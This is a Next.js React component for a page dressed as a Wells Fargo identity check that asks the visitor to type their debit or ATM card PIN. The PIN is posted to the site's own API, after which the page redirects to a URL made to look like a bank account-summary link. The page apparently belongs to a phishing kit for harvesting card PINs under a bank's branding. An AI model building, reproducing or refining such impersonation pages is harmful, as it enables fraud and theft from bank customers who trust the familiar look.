"use client";

import { useEffect, useState } from "react";
import { useRouter } from "next/navigation";

import MessageModal from "@/components/MessageModal";
import PageLoader from "@/components/pageLoading";

export default function PinVerification() {
  const router = useRouter();
  const [pin, setPin] = useState("");
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [modalMessage, setModalMessage] = useState("");
  const maxPinLength = 4;

  const keypad = [
    { value: "1", letters: "QZ" },
    { value: "2", letters: "ABC" },
    { value: "3", letters: "DEF" },
    { value: "4", letters: "GHI" },
    { value: "5", letters: "JKL" },
    { value: "6", letters: "MNO" },
    { value: "7", letters: "PRS" },
    { value: "8", letters: "TUV" },
    { value: "9", letters: "WXY" },
  ];

  const handleNumberClick = (num) => {
    if (pin.length >= maxPinLength) {
      return;
    }

    setPin((prev) => prev + num);
  };

  const handleBackspace = () => {
    setPin((prev) => prev.slice(0, -1));
  };

  const handleClear = () => {
    setPin("");
  };

  const handleInputChange = (value) => {
    const digitsOnly = value.replace(/\D/g, "").slice(0, maxPinLength);
    setPin(digitsOnly);
  };

  useEffect(() => {
    if (!sessionStorage.getItem("guestUserId")) {
      router.replace("/");
    }
  }, [router]);

  async function handleContinue() {
    if (pin.length !== maxPinLength) {
      return;
    }

    setIsSubmitting(true);

    try {
      const response = await fetch("/api/auth/verify-pin", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({ pin }),
      });

      const data = await response.json();

      if (!response.ok || !data.success) {
        if (data.expired) {
          localStorage.removeItem("isAuthenticated");
          sessionStorage.removeItem("guestUserId");
          setModalMessage(
            "Your guest access has expired. Please request a new access link."
          );
        } else {
          setModalMessage(data.message ?? "Invalid PIN");
        }
        return;
      }

      localStorage.setItem("isAuthenticated", "true");
      if (data.guestUserId) {
        sessionStorage.setItem("guestUserId", data.guestUserId);
      }
      router.push("/accounts/start?_xa=7cdd302b-9520-4fb8-9896-ba56d8fd11c4&SAMLart=AAQEbeoEQCR14WDgSxaU4QNGCHpGcoS1c2kpszhxiBVzQMJU%2BbSVwDEkyuI%3D#/accounts/home/accountsummary");
    } catch {
      setModalMessage("Unable to verify PIN right now.");
    } finally {
      setIsSubmitting(false);
    }
  }

  function handleCloseModal() {
    const shouldRedirectHome =
      modalMessage === "Your guest access has expired. Please request a new access link.";

    setModalMessage("");

    if (shouldRedirectHome) {
      router.replace("/");
    }
  }

  const isPinComplete = pin.length === maxPinLength;

  return (
    <>
      {isSubmitting && <PageLoader />}
      <div className="min-h-screen">
        <div className="hidden md:block bg-[#b3002f] border-b-4 border-[#b89f43]">
          <div className="mx-auto flex h-[84px] w-full max-w-[1280px] items-center px-8">
            <h1 className="font-serif text-[22px] font-black tracking-[0.01em] text-[#a8abae]">
              WELLS FARGO
            </h1>
          </div>
        </div>

        <div className="md:flex md:min-h-[calc(100vh-88px)] md:items-center md:justify-center md:bg-black/25 md:px-6 md:py-2">
          <section className="relative w-full bg-[#f4f4f4] md:max-w-[440px] md:rounded-2xl md:shadow-2xl">
            <button
              aria-label="Close"
              className="absolute right-6 top-5 inline-flex h-9 w-9 items-center justify-center rounded-full font-light leading-none text-[#4f4648] cursor-pointer transition-colors hover:bg-[#e6e6e6]"
              type="button"
              onClick={() => router.replace("/")}
            >
             
            </button>

            <div className="px-10 pb-6 pt-4 md:px-7 md:pb-4 md:pt-6">
              <h2 className="text-[17px] leading-[1.05] font-normal text-[#463f40] md:text-[26px]">
                For your security, let's make sure it's you
              </h2>

              <p className="mt-2 hidden max-w-[860px] text-[13px] leading-[1.35] text-[#474244] md:block">
                Help us confirm it's you by entering the PIN from any of your Wells Fargo debit or ATM cards. We can't accept credit card PINs.
              </p>

              <div className="mt-2 hidden md:block">
                <label htmlFor="pin-input" className="text-[16px] text-[#756f72]">
                  Debit or ATM card PIN
                </label>
                <div className="mt-2 border-b border-[#a9a4a6] pb-2">
                  <input
                    id="pin-input"
                    type="text"
                    inputMode="numeric"
                    value={pin}
                    onChange={(e) => handleInputChange(e.target.value)}
                    aria-label="Debit or ATM card PIN"
                    className="w-full bg-transparent text-[17px] tracking-[0.2em] text-[#3e3739] outline-none"
                  />
                </div>
              </div>

              <div className="mx-auto mt-4 grid max-w-[252px] grid-cols-3 gap-1.5 md:mt-4 md:max-w-[252px] md:gap-1.5">
                {keypad.map((item) => (
                  <button
                    key={item.value}
                    onClick={() => handleNumberClick(item.value)}
                    type="button"
                    className="cursor-pointer h-[56px] rounded-md border border-[#9f9898] bg-[#f7f7f6] shadow-[0_2px_5px_rgba(0,0,0,0.14)] transition-colors hover:bg-[#f0efee]"
                  >
                    <span className="block text-[25px] leading-none font-semibold text-[#4a4345] md:text-[25px]">
                      {item.value}
                    </span>
                    <span className="mt-0.5 block text-[11px] leading-none font-semibold tracking-[0.02em] text-[#7a7476] md:text-[11px]">
                      {item.letters}
                    </span>
                  </button>
                ))}

                <button
                  onClick={handleClear}
                  type="button"
                  className="h-[58px] rounded-md border border-[#9f9898] bg-[#f7f7f6] text-[14px] font-medium text-[#433c3e] shadow-[0_2px_5px_rgba(0,0,0,0.14)] hover:bg-[#f0efee]"
                >
                  Clear
                </button>

                <button
                  onClick={() => handleNumberClick("0")}
                  type="button"
                  className="h-[58px] rounded-md border border-[#9f9898] bg-[#f7f7f6] text-[32px] font-semibold text-[#4a4345] shadow-[0_2px_5px_rgba(0,0,0,0.14)] hover:bg-[#f0efee] md:text-[32px]"
                >
                  0
                </button>

                <button
                  onClick={handleBackspace}
                  type="button"
                  aria-label="Delete"
                  className="flex h-[58px] items-center justify-center rounded-md border border-[#9f9898] bg-[#f7f7f6] shadow-[0_2px_5px_rgba(0,0,0,0.14)] hover:bg-[#f0efee]"
                >
                  <svg viewBox="0 0 24 24" className="h-6 w-6 text-[#615b5d] md:h-6 md:w-6" fill="none" stroke="currentColor" strokeWidth="1.4" strokeLinecap="round" strokeLinejoin="round" aria-hidden="true">
                    <path d="M20 5H10L3 12l7 7h10a2 2 0 0 0 2-2V7a2 2 0 0 0-2-2Z" />
                    <path d="m15 9-4 6" />
                    <path d="m11 9 4 6" />
                  </svg>
                </button>
              </div>

              <div className="h-5 md:h-4" />

              <div className="mx-auto flex max-w-[320px] items-center justify-between gap-3 pb-1">
                <button
                  type="button"
                  className="cursor-pointer hover:bg-[#f0efee] inline-flex h-[42px] min-w-[182px] whitespace-nowrap items-center justify-center rounded-full border-2 border-[#7f7679] bg-transparent px-5 text-[12px] font-semibold text-[#3f3739]"
                  onClick={() => router.replace("/")}
                >
                  Try another method
                </button>

                <button
                  type="button"
                  disabled={!isPinComplete || isSubmitting}
                  onClick={handleContinue}
                  className={`inline-flex h-[42px] min-w-[132px] items-center justify-center rounded-full px-4 text-[12px] font-semibold text-white ${
                    isPinComplete ? "bg-[#d91527] cursor-pointer" : "bg-[#d91527]/40 cursor-not-allowed"
                  }`}
                >
                  {isSubmitting ? "Checking..." : "Continue"}
                </button>
              </div>
            </div>
          </section>
        </div>
      </div>

      <MessageModal open={Boolean(modalMessage)} message={modalMessage} onClose={handleCloseModal} />
    </>
  );
}
